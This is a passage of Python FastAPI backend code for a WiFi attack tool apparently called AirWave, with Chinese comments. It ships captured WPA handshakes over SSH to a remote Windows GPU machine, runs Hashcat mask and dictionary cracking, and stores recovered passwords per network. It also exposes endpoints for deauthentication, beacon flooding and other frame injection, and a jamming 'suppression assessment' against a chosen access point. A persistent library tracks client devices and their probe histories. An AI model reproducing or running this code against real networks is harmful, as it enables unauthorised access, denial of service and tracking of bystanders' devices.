        hashcat_dir = _hp.rsplit("/", 1)[0]
        hashcat_exe = _hp.rsplit("/", 1)[-1]
        remote_hash = f"{hashcat_dir}/wifi_attack_hash.hc22000"
        remote_hash_rel = ".\\wifi_attack_hash.hc22000"

        r = subprocess.run(
            scp_cmd(config) + ["/tmp/wifi_hash_copy.hc22000", f"{win_user}@{win_host}:{remote_hash}"],
            capture_output=True, text=True, timeout=30,
        )
        if r.returncode != 0:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"SCP 上传失败: {r.stderr.strip()[:200]}"}
            return

        log_attack("上传成功，启动 Hashcat...")
        with state_lock:
            attack_state["status"] = "cracking"

        try:
            hashcat_cmd = build_hashcat_ps(config, remote_hash_rel, params)
        except ValueError as ve:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": str(ve)}
            return
        mode_txt = {"mask": "掩码暴力", "dict": "字典攻击", "hybrid6": "字典+掩码", "hybrid7": "掩码+字典"}.get(params.get("mode", "mask"), "掩码暴力")
        log_attack(f"Hashcat 运行中（{mode_txt}，GPU 加速）...")
        output = run_hashcat_stream(config, hashcat_cmd, timeout=3600)
        if output.endswith("TIMEOUT"):
            log_attack("Hashcat 运行超时（3600秒）")
            with state_lock:
                attack_state["status"] = "error"
                attack_state["result"] = {"error": "Hashcat 运行超时（3600秒），可缩小掩码空间或用字典"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        password = None
        if "Cracked" in output:
            for line in output.split("\n"):
                line = line.strip()
                if essid in line and ":" in line:
                    parts = line.split(":")
                    if len(parts) >= 5:
                        password = parts[-1].strip()
                        break
            if not password:
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("WPA*") or (bssid.replace(":", "").lower() in line.lower() and ":" in line):
                        parts = line.split(":")
                        if len(parts) >= 5:
                            password = parts[-1].strip()
                            break
        elif "Exhausted" in output:
            log_attack("掩码未命中，未找到密码")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {"error": "掩码未命中。请尝试更大的掩码空间或使用字典。"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        try:
            subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
        except Exception:
            pass

        if password:
            log_attack(f"破解成功！密码: {password}")
            known = load_known()
            known = [k for k in known if k["bssid"].lower() != bssid.lower()]
            known.append({
                "essid": essid,
                "bssid": bssid,
                "channel": channel,
                "password": password,
                "client": client_mac or "",
                "cracked_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            save_known(known)
            with state_lock:
                attack_state["status"] = "success"
                attack_state["result"] = {"essid": essid, "bssid": bssid, "password": password}
        else:
            log_attack("未破解（掩码空间已耗尽或超时）。")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {
                    "error": "掩码未命中。建议增加掩码长度、使用字典攻击，或确认密码复杂度。",
                    "reasons": [
                        "握手已成功取得，Hashcat 也跑完了，只是候选空间里没有真实密码。",
                        "失败点不在抓包，而在掩码/字典覆盖范围：目标密码长度、字符集或特殊字符超出当前设置。",
                    ],
                    "missing": [
                        f"当前模式: {params.get('mode', 'mask')}，掩码: {params.get('mask') or '(未设置)'}，字典: {params.get('wordlist') or '(未选择)'}",
                        "需要包含真实密码的候选空间（更长掩码、更全字典）",
                    ],
                    "advice": [
                        "先用 weakpass_2_wifi 系列字典跑一遍，再按结果长度做定向掩码。",
                        "掩码长度每加 1 位，空间扩大 10 倍（?d），注意估算耗时。",
                        "确认目标密码是否含大小写混合或符号，纯数字掩码打不到。",
                    ],
                }

    except Exception as e:
        log_attack(f"发生错误: {str(e)}")
        with state_lock:
            attack_state["status"] = "error"
            attack_state["result"] = {"error": str(e)[:300]}



# ============================================================
# FastAPI 路由
# ============================================================
app = FastAPI(title="WiFi Tool")
app.include_router(gps_router)


@app.middleware("http")
async def _no_store_api(request, call_next):
    """API 一律不缓存，避免浏览器回放上一轮的旧状态（例如空结果或 done）。"""
    response = await call_next(request)
    if request.url.path.startswith("/api/"):
        response.headers["Cache-Control"] = "no-store, max-age=0"
    return response


class ScanStartModel(BaseModel):
    duration: Optional[int] = None
    continuous: Optional[bool] = None


class ProbeStartModel(BaseModel):
    ssids: Optional[List[str]] = None
    dwell: Optional[float] = None


class LabStartModel(BaseModel):
    bssid: Optional[str] = None
    channel: Optional[int] = None
    seconds: Optional[int] = None
    mode: Optional[str] = "passive"
    frame: Optional[str] = "probe"
    sta: Optional[str] = ""
    ssids: Optional[str] = ""
    rate: Optional[int] = 100
    random_bssid: Optional[bool] = True
    engine: Optional[str] = "scapy"
    fill_mode: Optional[int] = 1
    pps: Optional[int] = 550
    payload: Optional[int] = 250


class PhyStartModel(BaseModel):
    channel: Optional[int] = 36
    frames: Optional[int] = 300


class RegdomainModel(BaseModel):
    country: str = ""



class ConfigModel(BaseModel):
    windows_host: str = ""
    windows_user: str = ""
    windows_password: str = ""
    windows_port: int = 22
    windows_host_alt: str = ""
    windows_port_alt: int = 6666
    hashcat_path: str = "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe"
    hashcat_mask: str = "?d?d?d?d?d?d?d?d"
    hashcat_mode: str = "22000"
    hashcat_workload: int = 2
    hashcat_device: int = 2
    hashcat_force: bool = True
    wordlist_dir: str = ""
    scan_duration: int = 45
    scan_refresh: int = 2
    scan_continuous: bool = True
    deauth_rounds: int = 3
    deauth_frames: int = 10
    deauth_wait: int = 18


class AttackModel(BaseModel):
    bssid: str
    channel: int
    essid: str
    mode: str = "mask"
    mask: str = ""
    charset: str = ""
    dictionary: str = ""
    workload: int = 2
    device: int = 2
    force: bool = True
    hash_mode: str = "22000"


@app.get("/fonts/{filename}")
async def font_file(filename: str):
    safe_name = Path(filename).name
    fpath = FONTS_DIR / safe_name
    if not fpath.is_file():
        raise HTTPException(status_code=404, detail="font not found")
    media_type = "font/woff2" if safe_name.endswith(".woff2") else "text/plain; charset=utf-8"
    return FileResponse(str(fpath), media_type=media_type,
                        headers={"Cache-Control": "public, max-age=31536000, immutable"})


@app.get("/", response_class=HTMLResponse)
async def index():
    return HTMLResponse(content=HTML_PAGE, headers={"Cache-Control": "no-store, max-age=0"})


@app.get("/api/config")
async def get_config():
    return load_config()


@app.post("/api/config")
async def post_config(cfg: ConfigModel):
    save_config(cfg.dict())
    return {"ok": True}



@app.post("/api/worker/test")
async def test_worker(cfg: ConfigModel):
    """测试 Windows 计算节点连通性和 Hashcat 可用性"""
    results = []
    def add_step(name, ok, detail=""):
        results.append({"name": name, "ok": ok, "detail": detail})
    c = cfg.dict()
    host, port = resolve_endpoint(c)
    user = c["windows_user"].strip()
    hashcat_path = c["hashcat_path"].strip()
    if not host:
        add_step("配置检查", False, "Windows IP 未填写（主/备用均为空）")
        return {"ok": False, "results": results}
    if not user:
        add_step("配置检查", False, "Windows 用户名未填写")
        return {"ok": False, "results": results}
    auth_type = "密码认证" if c.get("windows_password", "").strip() else "免密认证"
    add_step("配置检查", True, f"{user}@{host}:{port}（{auth_type}，自动选通路）")
    # SSH 连通性
    try:
        r = subprocess.run(ssh_cmd(c) + ["whoami"], capture_output=True, text=True, timeout=15)
        if r.returncode == 0 and r.stdout.strip():
            add_step("SSH 连接", True, f"登录用户: {r.stdout.strip()}")
        else:
            err = r.stderr.strip()[:200] or "返回码非0"
            add_step("SSH 连接", False, err)
            return {"ok": False, "results": results}
    except subprocess.TimeoutExpired:
        add_step("SSH 连接", False, "连接超时（10秒），请检查 IP、端口、防火墙和密码")
        return {"ok": False, "results": results}
    except Exception as e:
        add_step("SSH 连接", False, str(e)[:200])
        return {"ok": False, "results": results}
    # 系统信息
    try:
        r = subprocess.run(ssh_cmd(c) + [
            "powershell -Command \"[System.Environment]::OSVersion.VersionString; (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB\""],
            capture_output=True, text=True, timeout=15)
        if r.returncode == 0:
            lines = [x.strip() for x in r.stdout.strip().split("\n") if x.strip()]
            info = f"Windows {lines[0]}" if lines else "未知"
            if len(lines) > 1:
                try: info += f"，内存 {float(lines[1]):.1f} GB"
                except Exception: pass
            add_step("系统信息", True, info)
        else:
            add_step("系统信息", True, "（获取失败，不影响使用）")
    except Exception:
        add_step("系统信息", True, "（获取失败，不影响使用）")
    # GPU 检测
    try:
        r = subprocess.run(ssh_cmd(c) + ["nvidia-smi --query-gpu=name,memory.total --format=csv,noheader"],
                           capture_output=True, text=True, timeout=15)
        if r.returncode == 0 and r.stdout.strip():
            add_step("NVIDIA GPU", True, r.stdout.strip().split("\n")[0].strip())
        else:
            add_step("NVIDIA GPU", False, "未检测到 NVIDIA GPU，Hashcat 将无法 GPU 加速")
    except Exception:
        add_step("NVIDIA GPU", False, "检测失败")
    # Hashcat 文件
    if not hashcat_path:
        add_step("Hashcat 路径", False, "未配置 Hashcat 路径")
        return {"ok": False, "results": results}
    _hp = hashcat_path.replace("\\", "/")
    hashcat_dir = _hp.rsplit("/", 1)[0]
    hashcat_exe = _hp.rsplit("/", 1)[-1]
    try:
        r = subprocess.run(ssh_cmd(c) + [
            f"powershell -Command \"if (Test-Path '{hashcat_path}') {{ Write-Output 'EXISTS' }} else {{ Write-Output 'NOT_FOUND' }}\""],
            capture_output=True, text=True, timeout=15)
        if "EXISTS" in r.stdout:
            add_step("Hashcat 文件", True, hashcat_path)
        else:
            add_step("Hashcat 文件", False, f"文件不存在: {hashcat_path}")
            return {"ok": False, "results": results}
    except Exception as e:
        add_step("Hashcat 文件", False, str(e)[:200])
        return {"ok": False, "results": results}
    # Hashcat 版本
    try:
        r = subprocess.run(ssh_cmd(c) + [
            f"powershell -Command \"cd '{hashcat_dir}'; .\\{hashcat_exe} --version\""],
            capture_output=True, text=True, timeout=20)
        version = r.stdout.strip().split("\n")[0].strip() if r.stdout.strip() else ""
        if version:
            add_step("Hashcat 运行", True, f"版本 {version}")
        else:
            add_step("Hashcat 运行", False, (r.stderr.strip() or "执行失败")[:200])
            return {"ok": False, "results": results}
    except Exception as e:
        add_step("Hashcat 运行", False, str(e)[:200])
        return {"ok": False, "results": results}
    all_ok = all(r["ok"] for r in results)
    return {"ok": all_ok, "results": results}
@app.post("/api/scan/start")
async def start_scan(req: Optional[ScanStartModel] = None):
    config = load_config()
    if req is not None and req.continuous is not None:
        continuous = req.continuous
    else:
        continuous = config.get("scan_continuous", False)
    if req is not None and req.duration:
        dur = 0 if continuous else int(req.duration)
    else:
        dur = 0 if continuous else int(config.get("scan_duration", 45))
    # 继续扫描不覆盖已有结果：把当前结果作为新扫描的种子
    with state_lock:
        prev_aps = list(scan_state.get("aps") or []) if continuous else []
        prev_unassoc = list(scan_state.get("unassociated") or []) if continuous else []
    scan_id = new_scan_id()
    t = threading.Thread(target=run_scan,
                         args=(dur, continuous,
                               prev_aps if prev_aps else None,
                               prev_unassoc if prev_unassoc else None,
                               scan_id),
                         daemon=True)
    t.start()
    return {"ok": True, "scan_id": scan_id}


@app.post("/api/scan/stop")
async def stop_scan():
    global scan_stop_flag
    scan_stop_flag = True
    return {"ok": True}


@app.post("/api/probe/start")
async def start_probe(req: Optional[ProbeStartModel] = None):
    """启动主动 Probe。单网卡必须独占：扫描/攻击进行中直接拒绝。"""
    global probe_state
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            raise HTTPException(409, "扫描进行中，先停止扫描再做主动 Probe（同一块网卡不能同时发射和跳频）")
        if attack_state.get("status") in ACTIVE_ATTACK_STATES or str(attack_state.get("status", "")).startswith("deauth_round_"):
            raise HTTPException(409, "攻击进行中，先等攻击结束再做主动 Probe")
        if probe_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "主动 Probe 正在运行，请等本轮结束")
    targets = []
    for s in ((req.ssids if req else None) or []):
        s = str(s).strip()[:32]
        if s and s not in targets:
            targets.append(s)
    dwell = 0.45
    if req is not None and req.dwell is not None:
        dwell = max(0.2, min(1.5, float(req.dwell)))
    started = time.time()
    with state_lock:
        probe_state = {"status": "starting", "started_at": started, "finished_at": None,
                       "targets": ["<broadcast>"] + targets, "channels": [], "disabled": [],
                       "skipped": [], "dfs": [], "responses": [], "sent": 0, "error": "",
                       "elapsed": 0}
    threading.Thread(target=run_active_probe, args=(targets, dwell), daemon=True).start()
    return {"ok": True, "started_at": started, "targets": ["<broadcast>"] + targets}


@app.get("/api/probe/status")
async def probe_status():
    with state_lock:
        data = dict(probe_state)
    if data.get("started_at") and data.get("status") in ("starting", "running"):
        data["elapsed"] = round(time.time() - float(data["started_at"]), 1)
    return data


@app.post("/api/lab/start")
async def start_lab(req: LabStartModel):
    """实验室：被动抓帧，或主动 Probe 探测；同一射频互斥。"""
    global lab_state, lab_cancel_event
    mode = (req.mode or "passive").strip().lower()
    if mode not in ("passive", "active"):
        raise HTTPException(400, "mode 只支持 passive / active")
    frame = (req.frame or "probe").strip().lower()
    lab_frames = {
        "probe", "probe_response", "deauth", "disassoc", "beacon", "csa",
        "csa_action", "quiet", "tim", "rts", "cts", "ack", "bar", "ba",
        "pspoll", "delba", "airpwn", "prins", "beacon_flood",
    }
    if frame not in lab_frames:
        raise HTTPException(400, f"不支持的帧类型: {frame}")
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            raise HTTPException(409, "扫描进行中，先停止扫描再做实验室检测")
        if attack_state.get("status") in ACTIVE_ATTACK_STATES or str(attack_state.get("status", "")).startswith("deauth_round_"):
            raise HTTPException(409, "攻击进行中，先等攻击结束")
        if probe_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "主动 Probe 正在运行")
        if lab_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "实验室检测正在运行")
        if assess_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "同信道压制评估正在运行")
        target = None
        if req.bssid:
            for ap in scan_state.get("aps", []):
                if str(ap.get("bssid", "")).lower() == req.bssid.lower():
                    target = ap
                    break
        bssid = (target or {}).get("bssid") or (req.bssid or "")
        channel = int((target or {}).get("channel") or req.channel or 0)
        if not channel and frame == "beacon_flood":
            # 单射频一次只能在一个信道发射；“随机”是本次启动随机选一个
            # 非 DFS 信道，不是所有信道同时发射。
            channel = random.choice([1, 6, 11, 36, 40, 44, 48,
                                     149, 153, 157, 161, 165])
        if not channel:
            raise HTTPException(400, "需要目标信道：请先扫描并选择 AP，或传 channel")
        seconds = max(5, min(3600, int(req.seconds or 15)))
        essid = str((target or {}).get("essid") or "")
        flood_ssids = str(req.ssids or "").strip()
        if flood_ssids:
            essid = flood_ssids.replace("\n", ",").split(",")[0].strip()[:32]
        elif frame == "beacon_flood":
            essid = "AirWave-Lab"
        rate = max(10, min(1000, int(req.rate or 100)))
        engine = str(req.engine or "scapy").strip().lower()
        if engine not in ("scapy", "mdk4"):
            engine = "scapy"
        extra = {"ssids": flood_ssids, "rate": rate,
                 "random_bssid": bool(req.random_bssid), "engine": engine}
        started = time.time()
        lab_state = {"status": "starting", "mode": mode, "phase": "starting",
                     "started_at": started, "finished_at": None,
                     "target": {"bssid": bssid, "channel": channel, "essid": essid,
                                "protocol": (target or {}).get("protocol", ""),
                                "pmf": (target or {}).get("pmf", ""),
                                "frame": frame, "sta": (req.sta or "").strip().lower(),
                                "ssids": flood_ssids, "rate": rate, "engine": engine},
                     "seconds": seconds, "frames": [], "events": [], "summary": {},
                     "sent": 0, "tx_log": [], "responses": [], "send_errors": [],
                     "progress": 0, "elapsed": 0, "remaining": seconds, "error": "",
                     "frame": frame, "sta": (req.sta or "").strip().lower()}
    lab_cancel_event.clear()
    if mode == "active":
        threading.Thread(target=run_lab_active,
                         args=(bssid, channel, seconds, essid,
                               frame, (req.sta or "").strip().lower(), extra), daemon=True).start()
    else:
        threading.Thread(target=run_lab_detect,
                         args=(bssid, channel, seconds), daemon=True).start()
    return {"ok": True, "mode": mode, "frame": frame, "started_at": started,
            "target": lab_state["target"], "seconds": seconds}


@app.post("/api/lab/stop")
async def stop_lab():
    """停止当前实验室主动任务；保留已经发送的计数和样本。"""
    with state_lock:
        if lab_state.get("status") not in ("starting", "running"):
            return {"ok": False, "message": "没有正在运行的实验室任务"}
        lab_cancel_event.set()
        lab_state["phase"] = "stopping"
    try:
        subprocess.run(["sudo", "-n", "pkill", "-f", "lab_inject.py"],
                       capture_output=True, timeout=3)
        subprocess.run(["sudo", "-n", "pkill", "-f", "airwave_mdk4_"],
                       capture_output=True, timeout=3)
    except Exception:
        pass
    return {"ok": True, "message": "已请求停止"}


@app.get("/api/lab/status")
async def lab_status():
    with state_lock:
        data = dict(lab_state)
    if data.get("started_at") and data.get("status") in ("starting", "running"):
        data["elapsed"] = round(time.time() - float(data["started_at"]), 1)
    return data


@app.post("/api/lab/assess/start")
async def start_channel_assess(req: LabStartModel):
    """同信道压制评估：基线 / 压制 / 恢复三段抓 Beacon，比较目标 AP 存活。"""
    global assess_state, assess_cancel_event
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            raise HTTPException(409, "扫描进行中，先停止扫描再做评估")
        if lab_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "实验室检测正在运行")
        if assess_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "同信道压制评估正在运行")
        channel = int(req.channel or 0)
        bssid = (req.bssid or "").strip().lower()
        if not bssid:
            # 没有 BSSID 也允许做“信道占用”统计；只有指定 AP 才判定存活。
            pass
        if not channel:
            raise HTTPException(400, "需要目标信道")
        seconds = max(8, min(120, int(req.seconds or 20)))
        rate = max(10, min(1000, int(req.rate or 1000)))
        ssids = str(req.ssids or "").strip()
        if not ssids:
            raise HTTPException(400, "同信道评估至少需要 SSID 列表")
        fill_mode = 1 if int(req.fill_mode or 1) else 0
        engine = str(req.engine or "data").strip().lower()
        if engine not in ("cts", "rts", "data", "mdk4"):
            engine = "data"
        pps = max(10, min(1000, int(req.pps or 550)))
        payload_len = max(1, min(2304, int(req.payload or 250)))
        started = time.time()
        assess_state = {
            "status": "starting", "mode": "assess", "phase": "starting",
            "started_at": started, "finished_at": None,
            "channel": channel, "seconds": seconds,
            "target": {"bssid": bssid, "channel": channel,
                       "ssids": ssids, "rate": rate, "fill_mode": fill_mode,
                       "engine": engine, "pps": pps, "payload": payload_len},
            "progress": 0, "elapsed": 0, "baseline": {}, "during": {},
            "after": {}, "verdict": "", "loss_pct": None, "error": "",
            "ssids_count": len([x for x in ssids.replace("\n", ",").split(",") if x.strip()]),
        }
    assess_cancel_event.clear()
    threading.Thread(target=run_channel_assessment,
                     args=(channel, bssid, seconds, ssids, rate, fill_mode, engine, pps, payload_len),
                     daemon=True).start()
    return {"ok": True, "mode": "assess", "frame": "channel_assessment",
            "channel": channel, "target": assess_state["target"], "seconds": seconds}


@app.post("/api/lab/assess/stop")
async def stop_channel_assess():
    """停止同信道评估；helper 的 finally 会清理临时 pcap。"""
    global assess_proc
    if assess_state.get("status") not in ("starting", "running"):
        return {"ok": False, "message": "没有正在运行的评估"}
    assess_cancel_event.set()
    assess_state["phase"] = "stopping"
    try:
        if assess_proc is not None and assess_proc.poll() is None:
            assess_proc.terminate()
    except Exception:
        pass
    return {"ok": True, "message": "已请求停止"}


@app.get("/api/lab/assess/status")
async def channel_assess_status():
    data = dict(assess_state)
    if data.get("started_at") and data.get("status") in ("starting", "running"):
        data["elapsed"] = round(time.time() - float(data["started_at"]), 1)
    return data


def run_channel_assessment(channel, bssid, seconds, ssids, rate, fill_mode, engine="data", pps=550, payload_len=190):
    """后台运行 channel_assessment.py，并把进度合入 assess_state。"""
    global assess_state, assess_proc
    started = time.time()
    progress_path = f"/tmp/airwave_assess_{int(started)}_{uuid.uuid4().hex[:6]}.json"
    helper = str(BASE_DIR / "channel_assessment.py")
    payload = None
    try:
        if not os.path.exists(helper):
            raise RuntimeError("缺少 channel_assessment.py，请先同步后端文件")
        mon = ensure_monitor(load_config() or {})
        cmd = ["sudo", "-n", "python3", helper,
               "--iface", str(mon),
               "--channel", str(channel), "--seconds", str(seconds),
               "--rate", str(rate), "--ssids", ssids,
               "--fill-mode", str(fill_mode),
               "--engine", str(engine), "--pps", str(pps),
               "--payload", str(payload_len),
               "--progress-file", progress_path]
        if bssid:
            cmd += ["--bssid", bssid]
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL, text=True)
        assess_proc = proc
        with state_lock:
            assess_state.update({"status": "running", "phase": "baseline"})
        while proc.poll() is None:
            if assess_cancel_event.is_set() and proc.poll() is None:
                proc.terminate()
            try:
                if os.path.exists(progress_path):
                    with open(progress_path, "r", encoding="utf-8") as f:
                        p = json.load(f)
                    with state_lock:
                        assess_state.update({
                            "phase": p.get("phase") or "running",
                            "progress": int(p.get("progress") or 0),
                            "elapsed": round(time.time() - started, 1),
                            "baseline": p.get("baseline") or {},
                            "during": p.get("during") or {},
                            "after": p.get("after") or {},
                            "verdict": p.get("verdict") or "",
                            "loss_pct": p.get("loss_pct"),
                            "occupancy": p.get("occupancy") or {},
                            "engine": p.get("engine"),
                            "error": p.get("error") or "",
                        })
            except Exception:
                pass
            time.sleep(0.5)
        if not payload and os.path.exists(progress_path):
            with open(progress_path, "r", encoding="utf-8") as f:
                payload = json.load(f)
        if not payload:
            raise RuntimeError("评估没有返回结果")
        payload["status"] = "done" if payload.get("ok") else "error"
        payload["phase"] = "done" if payload.get("ok") else "error"
        payload["mode"] = "assess"
        payload["frame"] = "channel_assessment"
        payload["finished_at"] = time.time()
        with state_lock:
            assess_state = payload
            assess_state["elapsed"] = round(time.time() - started, 1)
            assess_state["progress"] = 100 if payload.get("ok") else assess_state.get("progress", 0)
        try:
            os.remove(progress_path)
        except Exception:
            pass
    except Exception as exc:
        with state_lock:
            assess_state = {"status": "error", "mode": "assess", "phase": "error",
                            "channel": channel, "target": {"bssid": bssid},
                            "seconds": seconds, "error": str(exc)[:300],
                            "progress": 0, "elapsed": round(time.time() - started, 1),
                            "baseline": {}, "during": {}, "after": {}, "verdict": ""}


@app.post("/api/phy/start")
async def start_phy(req: Optional[PhyStartModel] = None):
    """F05/F06：HT/VHT 带宽测试。单射频互斥，测试期间不能扫描/注入。"""
    global phy_state
    channel = int((req.channel if req else 36) or 36)
    frames = int((req.frames if req else 300) or 300)
    if not 1 <= channel <= 196:
        raise HTTPException(400, "信道范围 1–196")
    frames = max(50, min(2000, frames))
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            raise HTTPException(409, "扫描进行中，先停止扫描再做 PHY 带宽测试")
        if attack_state.get("status") in ACTIVE_ATTACK_STATES or str(attack_state.get("status", "")).startswith("deauth_round_"):
            raise HTTPException(409, "攻击进行中，先等攻击结束")
        if probe_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "主动 Probe 正在运行")
        if lab_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "实验室检测正在运行")
        if phy_state.get("status") in ("starting", "running"):
            raise HTTPException(409, "PHY 带宽测试正在运行")
        started = time.time()
        phy_state = {"status": "starting", "started_at": started, "finished_at": None,
                     "channel": channel, "frames": frames, "results": [],
                     "current": "", "error": "", "progress_path": ""}
    threading.Thread(target=run_phy_width_test, args=(channel, frames), daemon=True).start()
    return {"ok": True, "channel": channel, "frames": frames, "started_at": started}


@app.get("/api/phy/status")
async def phy_status():
    with state_lock:
        data = dict(phy_state)
    if data.get("status") in ("starting", "running"):
        progress = data.get("progress_path") or str(BASE_DIR / "phy_test_progress.json")
        if os.path.exists(progress):
            try:
                with open(progress, "r", encoding="utf-8") as f:
                    live = json.load(f)
                if isinstance(live, dict):
                    data["results"] = live.get("results", data.get("results", []))
                    data["current"] = live.get("current", data.get("current", ""))
                    data["error"] = live.get("error", data.get("error", ""))
            except Exception:
                pass
        data["elapsed"] = round(time.time() - float(data["started_at"]), 1) if data.get("started_at") else 0
    return data


@app.get("/api/library")
async def library_search(q: str = ""):
    """按 BSSID/ESSID 查询永久 WiFi 资源库。"""
    lib = load_library()
    ql = (q or "").strip().lower()
    items = []
    for rec in lib["aps"].values():
        # 支持按 BSSID / SSID / 客户端 MAC 查询
        hay = str(rec.get("bssid", "")) + " " + str(rec.get("essid", ""))
        if ql and ql not in hay.lower():
            client_hit = any(ql in str(mac).lower() for mac in (rec.get("clients") or {}))
            if not client_hit:
                continue
        # 兼容旧库：返回时补齐新字段
        for f, default in (("frequency", 0), ("auth_mode", ""), ("vendor", ""), ("type", "WIFI"),
                           ("best_rssi", None), ("last_rssi", None), ("beacons", 0), ("ivs", 0), ("lan_ip", "")):
            rec.setdefault(f, default)
        if not rec.get("frequency"):
            rec["frequency"] = channel_to_frequency(rec.get("channel", ""))
        if not rec.get("auth_mode"):
            rec["auth_mode"] = build_auth_mode(rec.get("privacy", ""), rec.get("cipher", ""), rec.get("authentication", ""))
        _apply_ap_type(rec, rec.get("updated_at") or "")
        scans = rec.get("scans") or []
        # 旧版/外部导入记录可能只有 scans，没有聚合字段，这里回退计算
        if not rec.get("first_seen") and scans:
            rec["first_seen"] = min((s.get("at", "") for s in scans if s.get("at")), default="")
        if not rec.get("last_seen") and scans:
            rec["last_seen"] = max((s.get("at", "") for s in scans if s.get("at")), default="")
        if not rec.get("scan_count"):
            rec["scan_count"] = len(scans)
        if not rec.get("total_scan_seconds"):
            rec["total_scan_seconds"] = sum(int(s.get("duration", 0) or 0) for s in scans)
        item = dict(rec)
        item["client_count"] = len(rec.get("clients") or {})
        items.append(item)
    items.sort(key=lambda x: x.get("last_seen", ""), reverse=True)
    devices = _library_devices_with_fallback(lib)
    unassoc_count = sum(1 for d in devices.values() if isinstance(d, dict) and d.get("association") != "associated")
    return {"ok": True, "count": len(items), "device_count": len(devices),
            "unassociated_count": unassoc_count,
            "updated_at": lib.get("updated_at", ""), "items": items}


def _library_devices_with_fallback(lib: dict) -> dict:
    """设备档案优先用 devices；旧库没有 devices 时从 AP 客户端补一份。"""
    devices = dict(lib.get("devices") or {})
    for ap in (lib.get("aps") or {}).values():
        if not isinstance(ap, dict):
            continue
        for mac, c in (ap.get("clients") or {}).items():
            key = str(mac).lower()
            if key in devices or not isinstance(c, dict):
                continue
            d = _device_default(key, c.get("last_seen") or c.get("sta_last_seen") or "")
            d["vendor"] = c.get("vendor", "")
            d["first_seen"] = c.get("first_seen") or c.get("sta_first_seen") or ""
            d["last_seen"] = c.get("last_seen") or c.get("sta_last_seen") or ""
            d["sta_first_seen"] = c.get("sta_first_seen", "")
            d["sta_last_seen"] = c.get("sta_last_seen", "")
            d["seen"] = c.get("seen", 0)
            d["best_rssi"] = c.get("best_rssi")
            d["last_rssi"] = c.get("last_rssi")
            d["packets"] = c.get("packets", 0)
            d["is_random"] = bool(c.get("is_random"))
            d["association"] = "associated"
            d["current_bssid"] = ap.get("bssid", "")
            d["current_essid"] = ap.get("essid", "")
            d["last_bssid"] = ap.get("bssid", "")
            d["last_essid"] = ap.get("essid", "")
            d["last_associated_at"] = c.get("last_seen", "")
            d["association_history"] = [{"at": c.get("last_seen", ""), "state": "associated",
                                        "bssid": ap.get("bssid", ""), "essid": ap.get("essid", "")}]
            d["probed_essids"] = _probe_list(c.get("probed_essids"))
            d["probe_history"] = [
                {"ssid": s, "count": 0, "first_seen": c.get("first_seen", ""), "last_seen": c.get("last_seen", "")}
                for s in d["probed_essids"]
            ]
            d["probe_events"] = []
            devices[key] = d
    for d in devices.values():
        if isinstance(d, dict):
            _apply_device_type(d, d.get("updated_at") or "")
    return devices


@app.get("/api/devices")
async def list_devices(q: str = ""):
    """列出所有设备档案（含已关联与未关联/探测中的设备）。"""
    lib = load_library()
    devices = _library_devices_with_fallback(lib)
    ql = (q or "").strip().lower()
    items = []
    for d in devices.values():
        if not isinstance(d, dict):
            continue
        if ql:
            hay = " ".join([
                str(d.get("mac", "")), str(d.get("vendor", "")),
                str(d.get("current_essid", "")), str(d.get("last_essid", "")),
                " ".join(_probe_list(d.get("probed_essids"))),
            ]).lower()
            if ql not in hay:
                continue
        item = dict(d)
        item["association"] = item.get("association") or "none"
        items.append(item)
    items.sort(key=lambda x: x.get("last_seen", ""), reverse=True)
    return {"ok": True, "count": len(items), "items": items}


@app.get("/api/device")
async def device_detail(mac: str):
    """单个设备档案：当前关联状态 + Probe 历史 + 状态变化。"""
    lib = load_library()
    devices = _library_devices_with_fallback(lib)
    key = (mac or "").strip().lower()
    d = devices.get(key)
    if not isinstance(d, dict):
        # 扫描进行中还没入库时，直接从内存里的 scan_state 生成临时档案
        with state_lock:
            live = scan_state
        now_str = time.strftime("%Y-%m-%d %H:%M:%S")
        started = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(live.get("started_at") or time.time()))
        stations = []
        for s in (live.get("unassociated") or []):
            if isinstance(s, dict) and str(s.get("mac") or "").strip().lower() == key:
                stations.append((s, ""))
        for ap in (live.get("aps") or []):
            for cmac, c in ((ap.get("clients") or {}).items()):
                if str(cmac).strip().lower() == key:
                    c = dict(c)
                    c.setdefault("bssid", ap.get("bssid"))
                    c.setdefault("mac", cmac)
                    c.setdefault("association", "associated")
                    stations.append((c, ap.get("essid") or ""))
        if stations:
            tmp = {}
            for s, essid in stations:
                _upsert_device(tmp, s, essid, started, now_str)
            d = tmp.get(key)
    if not isinstance(d, dict):
        return {"ok": False, "error": "没有这台设备的记录"}
    return {"ok": True, "device": d}


@app.get("/api/library/export")
def library_export():
    lib = load_library()
    stamp = time.strftime("%Y%m%d_%H%M%S")
    out = LIBRARY_DIR / f"airwave_library_{stamp}.json"
    out.write_text(json.dumps(lib, ensure_ascii=False, indent=1), encoding="utf-8")
    return FileResponse(str(out), media_type="application/json", filename=out.name)


